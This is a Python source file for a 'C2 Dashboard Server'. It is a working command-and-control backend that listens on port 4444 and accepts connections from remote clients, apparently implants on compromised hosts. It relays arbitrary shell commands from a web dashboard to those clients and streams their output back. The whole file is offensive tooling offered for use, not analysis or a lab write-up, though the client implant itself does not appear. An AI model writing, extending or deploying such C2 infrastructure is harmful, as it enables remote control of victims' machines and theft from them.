#!/usr/bin/env python3
"""
WORKING C2 Dashboard Server
No eventlet - uses threading instead
"""

from flask import Flask
from flask_socketio import SocketIO
import threading
import socket
import json
import time
from datetime import datetime

# Use threading instead of eventlet
app = Flask(__name__)
socketio = SocketIO(app, cors_allowed_origins="*", async_mode='threading')

# Store connected clients and activities
connected_clients = {}
activities = []
c2_server_socket = None

@app.route('/')
def home():
    return """
    <h1>🚀 C2 Dashboard Backend</h1>
    <p>React Dashboard connects to this server via WebSocket</p>
    <p>Status: <strong>Running</strong></p>
    """

@socketio.on('connect')
def handle_connect():
    print('✅ React Dashboard Connected')
    socketio.emit('server_status', {'status': 'ready', 'message': 'Dashboard Connected'})
    socketio.emit('clients_update', list(connected_clients.values()))
    socketio.emit('activity_update', activities[-10:])

@socketio.on('start_c2_server')
def handle_start_c2_server():
    """Start the C2 socket server"""
    global c2_server_socket
    try:
        if c2_server_socket is None:
            c2_server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            c2_server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            c2_server_socket.bind(('0.0.0.0', 4444))
            c2_server_socket.listen(5)
            
            # Start accepting connections
            accept_thread = threading.Thread(target=accept_c2_connections)
            accept_thread.daemon = True
            accept_thread.start()
            
            log_activity("C2 Server started on port 4444")
            socketio.emit('server_status', {'status': 'running', 'port': 4444})
            print("🎯 C2 Socket Server started on port 4444")
            
    except Exception as e:
        print(f"❌ Error starting C2 server: {e}")

def accept_c2_connections():
    """Accept incoming C2 client connections"""
    global c2_server_socket
    while True:
        try:
            client_socket, client_address = c2_server_socket.accept()
            client_id = f"{client_address[0]}:{client_address[1]}"
            
            print(f"✅ New C2 client: {client_id}")
            
            # Store client
            client_data = {
                'id': client_id,
                'ip': client_address[0],
                'port': client_address[1],
                'connected_at': datetime.now().strftime('%H:%M:%S'),
                'socket': client_socket,
                'status': 'connected'
            }
            connected_clients[client_id] = client_data
            
            # Notify dashboard
            log_activity(f"{client_id} connected")
            socketio.emit('client_connected', client_data)
            socketio.emit('clients_update', list(connected_clients.values()))
            
            # Handle client in separate thread
            client_thread = threading.Thread(
                target=handle_c2_client,
                args=(client_socket, client_id)
            )
            client_thread.daemon = True
            client_thread.start()
            
        except Exception as e:
            print(f"❌ Accept error: {e}")

def handle_c2_client(client_socket, client_id):
    """Handle individual C2 client"""
    try:
        while True:
            # Check for incoming data from client
            try:
                # Try to receive command results from client
                length_data = client_socket.recv(4, socket.MSG_DONTWAIT)
                if length_data:
                    data_length = int.from_bytes(length_data, byteorder='big')
                    chunks = []
                    bytes_received = 0
                    while bytes_received < data_length:
                        chunk = client_socket.recv(min(4096, data_length - bytes_received))
                        if not chunk:
                            break
                        chunks.append(chunk)
                        bytes_received += len(chunk)
                    
                    if chunks:
                        json_data = b''.join(chunks).decode('utf-8')
                        response = json.loads(json_data)
                        
                        # Send response to dashboard
                        socketio.emit('command_response', {
                            'client_id': client_id,
                            'output': response.get('output', 'No output'),
                            'command': response.get('command', 'unknown')
                        })
                        log_activity(f"Response from {client_id}: {response.get('command', 'unknown')}")
                        
            except BlockingIOError:
                # No data available, continue
                pass
            except Exception as e:
                print(f"❌ Client {client_id} receive error: {e}")
            
            time.sleep(0.1)  # Small delay to prevent CPU overload
            
    except Exception as e:
        print(f"❌ Client {client_id} error: {e}")
    finally:
        # Clean up disconnected client
        if client_id in connected_clients:
            del connected_clients[client_id]
        log_activity(f"{client_id} disconnected")
        socketio.emit('client_disconnected', {'client_id': client_id})
        socketio.emit('clients_update', list(connected_clients.values()))

@socketio.on('send_command')
def handle_send_command(data):
    """Send command to C2 client from dashboard"""
    client_id = data.get('client_id')
    command = data.get('command')
    
    if client_id in connected_clients:
        try:
            client_socket = connected_clients[client_id]['socket']
            
            # Send command to client
            cmd_data = {
                'type': 'command',
                'command': command,
                'timestamp': datetime.now().isoformat()
            }
            
            json_data = json.dumps(cmd_data).encode('utf-8')
            client_socket.send(len(json_data).to_bytes(4, byteorder='big'))
            client_socket.send(json_data)
            
            log_activity(f"Sent to {client_id}: {command}")
            print(f"📡 Command sent to {client_id}: {command}")
            
        except Exception as e:
            print(f"❌ Error sending command: {e}")
            log_activity(f"Error sending to {client_id}: {str(e)}")

@socketio.on('simulate_client')
def handle_simulate_client():
    """Simulate a client for demo purposes"""
    client_id = f"demo_{len(connected_clients) + 1}"
    client_data = {
        'id': client_id,
        'ip': '192.168.1.100',
        'port': '12345', 
        'connected_at': datetime.now().strftime('%H:%M:%S'),
        'status': 'connected'
    }
    connected_clients[client_id] = client_data
    
    log_activity(f"{client_id} connected (simulated)")
    socketio.emit('client_connected', client_data)
    socketio.emit('clients_update', list(connected_clients.values()))

def log_activity(message):
    """Add activity to log and notify dashboard"""
    timestamp = datetime.now().strftime('%H:%M:%S')
    activity = f"{timestamp} - {message}"
    activities.append(activity)
    socketio.emit('activity_update', activities[-10:])

if __name__ == '__main__':
    print("""
    🚀 C2 DASHBOARD SERVER STARTING...
    ==================================
    📊 React Dashboard: http://localhost:3000
    🔗 Backend API:     http://localhost:5000  
    🎯 C2 Socket:       port 4444
    ==================================
    """)
    
    # Start the server
    socketio.run(app, host='0.0.0.0', port=8080, debug=False)